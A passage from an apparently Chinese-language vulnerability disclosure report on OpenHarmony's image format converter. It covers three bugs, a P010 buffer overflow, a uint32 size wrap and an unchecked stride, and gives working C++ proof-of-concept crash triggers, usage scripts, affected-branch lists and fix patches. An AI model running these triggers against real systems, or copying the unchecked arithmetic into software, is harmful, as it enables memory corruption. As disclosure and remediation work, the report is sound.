    uint32_t bufferSize;
    uint32_t yStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uvOffset;
    void *context;
    YUVConvertColorSpaceDetails yuvConvertCSDetails;
};

using ConvertFn = bool (*)(const uint8_t *, const RGBDataInfo &, DestConvertInfo &, int32_t);

static const char *kSym =
    "_ZN4OHOS5Media23ImageFormatConvertUtils21RGBA1010102ToNV21P010EPKhRKNS0_11RGBDataInfoERNS0_15DestConvertInfoENS0_10ColorSpaceE";

int main(int argc, char **argv)
{
    setvbuf(stdout, nullptr, _IONBF, 0);
    setvbuf(stderr, nullptr, _IONBF, 0);
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto fn = reinterpret_cast<ConvertFn>(dlsym(h, kSym));
    if (fn == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    const uint32_t w = 8, hgt = 8;
    std::vector<uint8_t> src(w * hgt * 4, 0x40);
    RGBDataInfo rgb = { static_cast<int32_t>(w), static_cast<int32_t>(hgt), w * 4 };

    const size_t pageSize = static_cast<size_t>(sysconf(_SC_PAGESIZE));
    uint8_t *region = static_cast<uint8_t *>(mmap(nullptr, 2 * pageSize,
        PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0));
    if (region == MAP_FAILED) {
        perror("mmap");
        return 2;
    }
    if (mprotect(region + pageSize, pageSize, PROT_NONE) != 0) {
        perror("mprotect");
        return 2;
    }
    memset(region, 0, 192);

    DestConvertInfo dest = {};
    dest.width = control ? w : 64u;
    dest.height = control ? hgt : 64u;
    dest.format = 12; /* PixelFormat::YCRCB_P010 */
    dest.allocType = 0;
    dest.buffer = region;
    dest.bufferSize = 192;
    dest.yStride = control ? 8u : 64u;
    dest.uvStride = control ? 8u : 64u;
    dest.yOffset = 0;
    dest.uvOffset = 0;

    uint64_t midSize = (static_cast<uint64_t>(dest.yStride) * dest.height +
        static_cast<uint64_t>(dest.uvStride) * ((dest.height + 1) / 2)) * 2;
    fprintf(stderr, "[run] %s RGBA1010102ToNV21P010 rgb=%ux%u dest=%ux%u bufferSize=%u yStride=%u "
        "uvStride=%u -> SwapNV21P010 midBufferSize=%llu (buffer at %p, page end %p)\n",
        control ? "control" : "trigger", w, hgt, dest.width, dest.height, dest.bufferSize, dest.yStride,
        dest.uvStride, static_cast<unsigned long long>(midSize),
        static_cast<void *>(dest.buffer), static_cast<void *>(region + pageSize));
    fflush(stderr);
    bool ok = fn(src.data(), rgb, dest, 2 /* ColorSpace::SRGB */);
    fprintf(stderr, "[run] returned %s\n", ok ? "true" : "false");
    fflush(stderr);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/image_p010_swap_bufsize_oob/run.sh      # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/image_p010_swap_bufsize_oob/run_gdb.sh  # gdb：libimage_native 0xbd049 = SwapNV21P010 image_format_convert_utils.cpp:387']

### 4. 影响分析

**影响的代码模块**：foundation/multimedia/image_framework

**影响的功能模块**：foundation/multimedia/image_framework · frameworks/innerkitsimpl/converter/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 4 = 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 SwapNV21P010 计算 midBufferSize 后校验 `destInfo.buffer != nullptr` 及 `destInfo.allocType != AllocatorType::DMA_ALLOC && destInfo.bufferSize < midBufferSize` 时返回 false，同时把 midBufferSize 乘法提升为 size_t（与上游 master ec5bd934 修复一致）；补丁见 cases/image_p010_swap_bufsize_oob/patch.diff（镜像 patches/image_p010_swap_bufsize_oob.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp
+++ b/foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp
@@ -371,10 +371,17 @@
 
 static bool SwapNV21P010(DestConvertInfo &destInfo)
 {
-    size_t midBufferSize = (destInfo.yStride * destInfo.height +
-                            destInfo.uvStride * ((destInfo.height + 1) / TWO_SLICES)) * TWO_SLICES;
+    size_t uvPlaneHeight = (static_cast<size_t>(destInfo.height) + 1) / TWO_SLICES;
+    size_t midBufferSize = (static_cast<size_t>(destInfo.yStride) * destInfo.height +
+                            static_cast<size_t>(destInfo.uvStride) * uvPlaneHeight) * TWO_SLICES;
     if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {
         IMAGE_LOGE("Invalid destination buffer size calculation!");
+        return false;
+    }
+    if (destInfo.buffer == nullptr ||
+        (destInfo.allocType != AllocatorType::DMA_ALLOC && destInfo.bufferSize < midBufferSize)) {
+        IMAGE_LOGE("Destination buffer is too small, need:%{public}zu actual:%{public}u",
+            midBufferSize, destInfo.bufferSize);
         return false;
     }
     uint8_t *midBuffer = nullptr;

```

---

## image-rgba1010102-budget-wrap

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework |
| 源码文件 | foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp:586-607（YUVToRGBA1010102SoftDecode：L589 uint32 乘法回绕） |
| 关键行号 | [589, 601] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-190, CWE-787 |

> 源码片段（`foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp:586-607（YUVToRGBA1010102SoftDecode：L589 uint32 乘法回绕）` 关键行号 [589, 601]，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return true;
}

static bool YUVToRGBA1010102SoftDecode(const YUVDataInfo &yDInfo, SrcConvertParam &srcParam,
                                       DestConvertParam &destParam)
{
    size_t midBufferSize = static_cast<size_t>(yDInfo.yWidth * yDInfo.yHeight * BYTES_PER_PIXEL_RGB);
    if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {
        IMAGE_LOGE("Invalid destination buffer size is 0!");
        return false;
    }
    uint8_t *midBuffer = nullptr;
    midBuffer = new(std::nothrow) uint8_t[midBufferSize]();
    if (midBuffer == nullptr) {
        IMAGE_LOGE("Apply space for dest buffer failed!");
        return false;
    }
    DestConvertParam midParam = {yDInfo.yWidth, yDInfo.yHeight};
    midParam.format = PixelFormat::RGB_888;
    midParam.buffer = midBuffer;
    midParam.slice[0] = midParam.buffer;
    midParam.stride[0] = static_cast<int>(yDInfo.yWidth * BYTES_PER_PIXEL_RGB);
    if (!SoftDecode(srcParam, midParam)) {
        IMAGE_LOGE("RGB manual conversion to YUV failed!");
        delete[] midBuffer;
        return false;
    }
    RGBDataInfo rgbInfo;
    rgbInfo.width = yDInfo.yWidth;

```

### 2. 漏洞详细描述

YUVToRGBA1010102SoftDecode 的 L589 计算 `size_t midBufferSize = static_cast<size_t>(yDInfo.yWidth * yDInfo.yHeight * BYTES_PER_PIXEL_RGB);`：括号内乘法为 uint32×uint32×uint32，w=45761,h=62571 时 45761*62571*3=8,589,934,593=2*2^32+1 回绕为 1，new uint8_t[1] 通过；随后 SoftDecode（swscale NV12→RGB888）按 45761×62571 输出，在 output.c:1948 yuv2rgb_write_full 的 `dest[0] = R >> 22` 越界写堆。同文件 L235 P010ToRGBA10101012SoftDecode、L479/L517 RGB10ToYuv/RGBA1010102ToP010SoftDecode 采用同一 uint32 乘法模式（未在本次 PoC 逐一触发）。master 08b939bc 已以 ImageUtils::CheckMulOverflow<uint32_t> + size_t 首操作数修复，本树与 5.0-7.0 未修。

**触发条件**：调用 NV12ToRGBA1010102(src=6GiB MAP_NORESERVE 匿名源缓冲, YUVDataInfo{yWidth=45761,yHeight=62571,uvWidth=22881,uvHeight=31286,yStride=45761,uvStride=45762,yOffset=0,uvOffset=45761*62571}, DestConvertInfo{width=45761,height=62571,format=RGBA_1010102,buffer=64B}, SRGB)。对照：w=8,h=8→midBufferSize=192，返回 true。

**影响路径**：ImageFormatConvertUtils::NV12ToRGBA1010102 / NV21ToRGBA1010102 → YUVToRGB10 → YUVToRGBA1010102SoftDecode（L586-607）

### 3. PoC 源代码

```c
/* Real-library client for image_framework RGBA1010102 conversion budget wrap.
 *
 * Target: real libimage_native.z.so
 *   OHOS::Media::ImageFormatConvertUtils::NV12ToRGBA1010102(
 *       const uint8_t* src, const YUVDataInfo& yDInfo, DestConvertInfo& destInfo, ColorSpace)
 *   symbol _ZN4OHOS5Media23ImageFormatConvertUtils17NV12ToRGBA1010102EPKhRKNS0_11YUVDataInfoERNS0_15DestConvertInfoENS0_10ColorSpaceE
 *
 * YUVToRGBA1010102SoftDecode computes
 *   size_t midBufferSize = (size_t)(yDInfo.yWidth * yDInfo.yHeight * 3);
 * with uint32_t arithmetic before the cast.  For w=45761, h=62571 the product
 * wraps to 1 (3*w*h mod 2^32 = 1), so new uint8_t[1] is allocated and then
 * SoftDecode (swscale NV12->RGB888) writes the full width*height*3 bytes.
 *
 *   ./client <lib> control  -> 8x8 NV12 -> RGBA1010102, returns true
 *   ./client <lib> trigger  -> w*h*3 wraps to 1 byte, heap overflow write
 */
#include <dlfcn.h>
#include <sys/mman.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <vector>

struct Size {
    int32_t width;
    int32_t height;
};

struct YUVDataInfo {
    Size imageSize;
    uint32_t yWidth;
    uint32_t yHeight;
    uint32_t uvWidth;
    uint32_t uvHeight;
    uint32_t yStride;
    uint32_t uStride;
    uint32_t vStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uOffset;
    uint32_t vOffset;
    uint32_t uvOffset;
};

struct YUVConvertColorSpaceDetails {
    uint8_t srcRange;
    uint8_t dstRange;
    int32_t srcYuvConversion;
    int32_t dstYuvConversion;
};

struct DestConvertInfo {
    uint32_t width;
    uint32_t height;
    int32_t format;
    int32_t allocType;
    uint8_t* buffer;
    uint32_t bufferSize;
    uint32_t yStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uvOffset;
    void* context;
    YUVConvertColorSpaceDetails yuvConvertCSDetails;
};

using ConvertFn = bool (*)(const uint8_t*, const YUVDataInfo&, DestConvertInfo&, int32_t);

static const char* kSym =
    "_ZN4OHOS5Media23ImageFormatConvertUtils17NV12ToRGBA1010102EPKhRKNS0_11YUVDataInfoERNS0_15DestConvertInfoENS0_10ColorSpaceE";

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto fn = reinterpret_cast<ConvertFn>(dlsym(h, kSym));
    if (fn == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    uint32_t w = control ? 8u : 45761u;
    uint32_t hgt = control ? 8u : 62571u;
    YUVDataInfo yuv = {};
    yuv.imageSize = { static_cast<int32_t>(w), static_cast<int32_t>(hgt) };
    yuv.yWidth = w;
    yuv.yHeight = hgt;
    yuv.uvWidth = (w + 1) / 2;
    yuv.uvHeight = (hgt + 1) / 2;
    yuv.yStride = w;
    yuv.uvStride = yuv.uvWidth * 2;
    yuv.yOffset = 0;
    yuv.uvOffset = w * hgt;
    std::vector<uint8_t> srcControl;
    std::vector<uint8_t> dst(control ? (w * hgt * 4) : 64, 0x00);
    uint8_t *srcPtr = nullptr;
    size_t srcMapSize = 0;
    if (control) {
        srcControl.assign((w * hgt * 3) / 2, 0x40);
        srcPtr = srcControl.data();
    } else {
        /* Give swscale a genuinely mapped (lazy zero-page) NV12 source so the
         * first fault observed is the 1-byte midBuffer destination overflow,
         * not an out-of-bounds read of the caller's source buffer. */
        size_t need = static_cast<size_t>(yuv.uvOffset) +
            static_cast<size_t>(yuv.uvStride) * static_cast<size_t>(yuv.uvHeight) + 4096;
        srcMapSize = need;
        void *m = mmap(nullptr, srcMapSize, PROT_READ | PROT_WRITE,
            MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
        if (m == MAP_FAILED) {
            perror("mmap src");
            return 2;
        }
        srcPtr = static_cast<uint8_t*>(m);
    }
    DestConvertInfo dest = {};
    dest.width = w;
    dest.height = hgt;
    dest.format = 10; /* PixelFormat::RGBA_1010102 */
    dest.allocType = 0;
    dest.buffer = dst.data();
    dest.bufferSize = static_cast<uint32_t>(dst.size());
    fprintf(stderr, "[run] %s NV12ToRGBA1010102 w=%u h=%u src=%p dst=%p (midBufferSize=(uint32)(w*h*3)=%u)\n",
        control ? "control" : "trigger", w, hgt, static_cast<void*>(srcPtr),
        static_cast<void*>(dst.data()), static_cast<uint32_t>(w * hgt * 3u));
    fflush(stderr);
    bool ok = fn(srcPtr, yuv, dest, 2 /* ColorSpace::SRGB */);
    fprintf(stderr, "[run] returned %s\n", ok ? "true" : "false");
    fflush(stderr);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/image_rgba1010102_budget_wrap/run.sh      # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/image_rgba1010102_budget_wrap/run_gdb.sh  # gdb：libohosffmpeg 0x64fc34 = output.c:1948']

### 4. 影响分析

**影响的代码模块**：foundation/multimedia/image_framework

**影响的功能模块**：foundation/multimedia/image_framework · frameworks/innerkitsimpl/converter/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 4 = 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

将四处 width*height*bytes 的中间缓冲计算提前用 64 位或显式溢出检查（与 master 08b939bc 一致：`CheckMulOverflow<uint32_t>(w,h,bpp)`，随后 `static_cast<size_t>(w)*h*bpp`），并拒绝超过 PIXEL_MAP_MAX_RAM_SIZE 的结果；不要在 uint32 中先乘后 cast。补丁见 cases/image_rgba1010102_budget_wrap/patch.diff（镜像 patches/image_rgba1010102_budget_wrap.patch，覆盖 L235/L479/L517/L589 四处）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp
+++ b/foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp
@@ -232,7 +232,11 @@
 static bool P010ToRGBA10101012SoftDecode(const YUVDataInfo &yDInfo, SrcConvertParam &srcParam,
                                          DestConvertParam &destParam)
 {
-    size_t midBufferSize = static_cast<size_t>(yDInfo.yWidth * yDInfo.yHeight * STRIDES_PER_PLANE);
+    if (static_cast<uint64_t>(yDInfo.yWidth) * yDInfo.yHeight * STRIDES_PER_PLANE > PIXEL_MAP_MAX_RAM_SIZE) {
+        IMAGE_LOGE("Invalid intermediate buffer size overflow!");
+        return false;
+    }
+    size_t midBufferSize = static_cast<size_t>(yDInfo.yWidth) * yDInfo.yHeight * STRIDES_PER_PLANE;
     if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {
         IMAGE_LOGE("Invalid destination buffer size is 0!");
         return false;
@@ -476,7 +480,11 @@
         IMAGE_LOGE("RGB conversion to YUV failed!");
         return false;
     }
-    size_t midBufferSize = static_cast<size_t>(rgbInfo.width * rgbInfo.height * STRIDES_PER_PLANE);
+    if (static_cast<uint64_t>(rgbInfo.width) * rgbInfo.height * STRIDES_PER_PLANE > PIXEL_MAP_MAX_RAM_SIZE) {
+        IMAGE_LOGE("Invalid intermediate buffer size overflow!");
+        return false;
+    }
+    size_t midBufferSize = static_cast<size_t>(rgbInfo.width) * rgbInfo.height * STRIDES_PER_PLANE;
     if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {
         IMAGE_LOGE("Invalid destination buffer size is 0!");
         return false;
@@ -514,7 +522,11 @@
 static bool RGBA1010102ToP010SoftDecode(const RGBDataInfo &rgbInfo, SrcConvertParam &srcParam,
                                         DestConvertParam &destParam, DestConvertInfo &destInfo)
 {
-    size_t midBufferSize = static_cast<size_t>(rgbInfo.width * rgbInfo.height * STRIDES_PER_PLANE);
+    if (static_cast<uint64_t>(rgbInfo.width) * rgbInfo.height * STRIDES_PER_PLANE > PIXEL_MAP_MAX_RAM_SIZE) {
+        IMAGE_LOGE("Invalid intermediate buffer size overflow!");
+        return false;
+    }
+    size_t midBufferSize = static_cast<size_t>(rgbInfo.width) * rgbInfo.height * STRIDES_PER_PLANE;
     if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {
         IMAGE_LOGE("Invalid destination buffer size is 0!");
         return false;
@@ -586,7 +598,11 @@
 static bool YUVToRGBA1010102SoftDecode(const YUVDataInfo &yDInfo, SrcConvertParam &srcParam,
                                        DestConvertParam &destParam)
 {
-    size_t midBufferSize = static_cast<size_t>(yDInfo.yWidth * yDInfo.yHeight * BYTES_PER_PIXEL_RGB);
+    if (static_cast<uint64_t>(yDInfo.yWidth) * yDInfo.yHeight * BYTES_PER_PIXEL_RGB > PIXEL_MAP_MAX_RAM_SIZE) {
+        IMAGE_LOGE("Invalid intermediate buffer size overflow!");
+        return false;
+    }
+    size_t midBufferSize = static_cast<size_t>(yDInfo.yWidth) * yDInfo.yHeight * BYTES_PER_PIXEL_RGB;
     if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {
         IMAGE_LOGE("Invalid destination buffer size is 0!");
         return false;

```

---

## image-stride-oob-read

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework |
| 源码文件 | foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert.cpp:415-439（CheckConvertDataInfo 无 stride 校验） |
| 关键行号 | [333, 350] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-125 |

> 源码片段（`foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert.cpp:415-439（CheckConvertDataInfo 无 stride 校验）` 关键行号 [333, 350]，摘自案例目录 `source_snippet.txt`）：

```c
{
    return size.width > 0 && size.height > 0;
}

bool ImageFormatConvert::CheckConvertDataInfo(const ConvertDataInfo &convertDataInfo)
{
    if (convertDataInfo.buffer == nullptr) {
        IMAGE_LOGE("buffer is null");
        return false;
    }

    if (!IsSupport(convertDataInfo.pixelFormat)) {
        IMAGE_LOGE("format is not support or invalid");
        return false;
    }

    if (!IsValidSize(convertDataInfo.imageSize)) {
        IMAGE_LOGE("image size is invalid");
        return false;
    }

    size_t requiredSize = GetBufferSizeByFormat(convertDataInfo.pixelFormat, convertDataInfo.imageSize);
    if (requiredSize == 0 || requiredSize > convertDataInfo.bufferSize) {
        IMAGE_LOGE("buffer size is wrong");
        return false;
    }

    return true;
}

size_t ImageFormatConvert::GetBufferSizeByFormat(PixelFormat format, const Size &size)
{
    size_t width = static_cast<size_t>(size.width);

```

### 2. 漏洞详细描述

CheckConvertDataInfo（image_format_convert.cpp:415-439）只检查源 buffer 非空、格式支持、imageSize 合法及 GetBufferSizeByFormat(pixelFormat, imageSize) <= bufferSize，未检查 ConvertDataInfo::stride。RGBConvert 在 srcDataInfo.stride != 0 时直接将其作为行跨距（L336-338），构造 RGBDataInfo{width,height,srcStride}；RGBToYuv（image_format_convert_utils.cpp:1333+）调用 AlignSrcBuffer(rgbInfo,...) 时按 stride/pixelBytes 计算宽度，宽高均为偶数时 AlignBufferCore（L1215-1225）直接返回 true 不做拷贝/校验；RGBToYuvParam 把 rgbInfo.stride 写入 srcParam.stride[0]，SoftDecode 写入 AVFrame::linesize[0] 后调用 sws_scale。超大 stride 使 swscale 读取源缓冲之外地址（libswscale/input.c:278 rgb16_32ToY_c_template）。反向/过小 stride 同样未被拒绝，可能造成行重叠或后续越界。v7.0 引入该 stride 覆盖逻辑；v5.0-6.0 始终由 CalcRGBStride 计算行跨距。

**触发条件**：调用 ImageFormatConvert::ConvertImageFormat(src, dest)：src.buffer 为 64x64 RGBA_8888（16384 字节堆缓冲），src.bufferSize=16384，src.imageSize=64x64，src.pixelFormat=RGBA_8888(3)，src.colorSpace=SRGB(2)，src.stride=0x10000000；dest.width=64，dest.height=64，dest.format=NV12(9)，dest.allocType=0。对照：同一输入 stride=0 时返回 0，dest.bufferSize=6144。

**影响路径**：ImageFormatConvert::ConvertImageFormat(const ConvertDataInfo&, DestConvertInfo&)（L354）→ RGBConvert（L319-352，L336-338 使用 srcDataInfo.stride）→ RGBToYuv → SoftDecode

### 3. PoC 源代码

```c
/* Real-library client for ImageFormatConvert unvalidated RGB source stride
 * (out-of-bounds read inside swscale).
 *
 * Target: real libimage_native.z.so
 *   OHOS::Media::ImageFormatConvert::ConvertImageFormat(
 *       const ConvertDataInfo& src, DestConvertInfo& dest)
 *   src: PixelFormat::RGBA_8888 64x64 (bufferSize=16384), stride=0x10000000
 *   dest: PixelFormat::NV12 64x64
 *
 * CheckConvertDataInfo validates only bufferSize >= width*height*4; it never
 * validates srcDataInfo.stride.  RGBConvert stores stride into RGBDataInfo and
 * RGBToYuvParam hands it straight to AVFrame::linesize[0].  Because width and
 * height are even, AlignSrcBuffer() skips its alignment copy and swscale reads
 * row 1 at src + 0x10000000 -> SIGSEGV.
 *
 *   ./client <lib> control  -> stride=0, conversion returns 0
 *   ./client <lib> trigger  -> stride=0x10000000, OOB read
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <vector>

struct Size {
    int32_t width;
    int32_t height;
};

struct YUVDataInfo {
    Size imageSize;
    uint32_t yWidth;
    uint32_t yHeight;
    uint32_t uvWidth;
    uint32_t uvHeight;
    uint32_t yStride;
    uint32_t uStride;
    uint32_t vStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uOffset;
    uint32_t vOffset;
    uint32_t uvOffset;
};

struct ConvertDataInfo {
    uint8_t* buffer;
    size_t bufferSize;
    Size imageSize;
    int32_t pixelFormat;
    int32_t colorSpace;
    YUVDataInfo yuvDataInfo;
    uint32_t stride;
};

struct YUVConvertColorSpaceDetails {
    uint8_t srcRange;
    uint8_t dstRange;
    int32_t srcYuvConversion;
    int32_t dstYuvConversion;
};

struct DestConvertInfo {
    uint32_t width;
    uint32_t height;
    int32_t format;
    int32_t allocType;
    uint8_t* buffer;
    uint32_t bufferSize;
    uint32_t yStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uvOffset;
    void* context;
    YUVConvertColorSpaceDetails yuvConvertCSDetails;
};

using ConvertFn = uint32_t (*)(const ConvertDataInfo&, DestConvertInfo&);

static const char* kSym =
    "_ZN4OHOS5Media18ImageFormatConvert18ConvertImageFormatERKNS0_15ConvertDataInfoERNS0_15DestConvertInfoE";

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto fn = reinterpret_cast<ConvertFn>(dlsym(h, kSym));
    if (fn == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    const uint32_t w = 64, hgt = 64;
    std::vector<uint8_t> src(static_cast<size_t>(w) * hgt * 4, 0x40);
    ConvertDataInfo info = {};
    info.buffer = src.data();
    info.bufferSize = src.size();
    info.imageSize = { static_cast<int32_t>(w), static_cast<int32_t>(hgt) };
    info.pixelFormat = 3;  /* PixelFormat::RGBA_8888 */
    info.colorSpace = 2;   /* ColorSpace::SRGB */
    info.stride = control ? 0u : 0x10000000u;

    DestConvertInfo dest = {};
    dest.width = w;
    dest.height = hgt;
    dest.format = 9;   /* PixelFormat::NV12 */
    dest.allocType = 0;
    fprintf(stderr, "[run] %s ConvertImageFormat src=64x64 RGBA_8888 stride=0x%x dest=64x64 NV12\n",
        control ? "control" : "trigger", info.stride);
    fflush(stderr);
    uint32_t ret = fn(info, dest);
    fprintf(stderr, "[run] returned %u dest.buffer=%p dest.bufferSize=%u\n", ret,
        static_cast<void*>(dest.buffer), dest.bufferSize);
    fflush(stderr);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/image_stride_oob_read/run.sh      # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/image_stride_oob_read/run_gdb.sh  # gdb：libohosffmpeg 0x644d95 = input.c:278']

### 4. 影响分析

**影响的代码模块**：foundation/multimedia/image_framework

**影响的功能模块**：foundation/multimedia/image_framework · frameworks/innerkitsimpl/converter/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 08b939bce6fc 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 2 = 运行实证 1 + 符号探测 1；not_affected 4；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 RGBConvert 中对 srcDataInfo.stride 增加校验：先调用 CalcRGBStride 得到最小行字节数 minStride；若 srcDataInfo.stride != 0，则要求 stride >= minStride 且 (uint64_t)stride*(height-1)+minStride <= bufferSize，否则返回 ERR_IMAGE_INVALID_PARAMETER；缓冲不足时先释放 CreateMemory 分配。补丁见 cases/image_stride_oob_read/patch.diff（镜像 patches/image_stride_oob_read.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert.cpp
+++ b/foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert.cpp
@@ -333,14 +333,28 @@
     destInfo.buffer = reinterpret_cast<uint8_t *>(m->data.data);
     destInfo.bufferSize = GetBufferSizeByFormat(destInfo.format, {destInfo.width, destInfo.height});
     uint32_t srcStride = 0;
+    uint32_t minStride = 0;
+    if (!CalcRGBStride(srcDataInfo.pixelFormat, srcDataInfo.imageSize.width, minStride)) {
+        IMAGE_LOGE("RGBConvert CalcRGBStride failed");
+        m->Release();
+        return ERR_IMAGE_INVALID_PARAMETER;
+    }
     if (srcDataInfo.stride != 0) {
-        srcStride = srcDataInfo.stride;
-    } else {
-        if (!CalcRGBStride(srcDataInfo.pixelFormat, srcDataInfo.imageSize.width, srcStride)) {
-            IMAGE_LOGE("RGBConvert CalcRGBStride failed");
+        if (srcDataInfo.stride < minStride) {
+            IMAGE_LOGE("RGBConvert stride is smaller than row size");
             m->Release();
             return ERR_IMAGE_INVALID_PARAMETER;
         }
+        uint64_t maxOffset = static_cast<uint64_t>(srcDataInfo.stride) *
+            static_cast<uint64_t>(srcDataInfo.imageSize.height - 1) + minStride;
+        if (maxOffset > srcDataInfo.bufferSize) {
+            IMAGE_LOGE("RGBConvert stride goes past end of source buffer");
+            m->Release();
+            return ERR_IMAGE_INVALID_PARAMETER;
+        }
+        srcStride = srcDataInfo.stride;
+    } else {
+        srcStride = minStride;
     }
     RGBDataInfo rgbDataInfo = {srcDataInfo.imageSize.width, srcDataInfo.imageSize.height, srcStride};
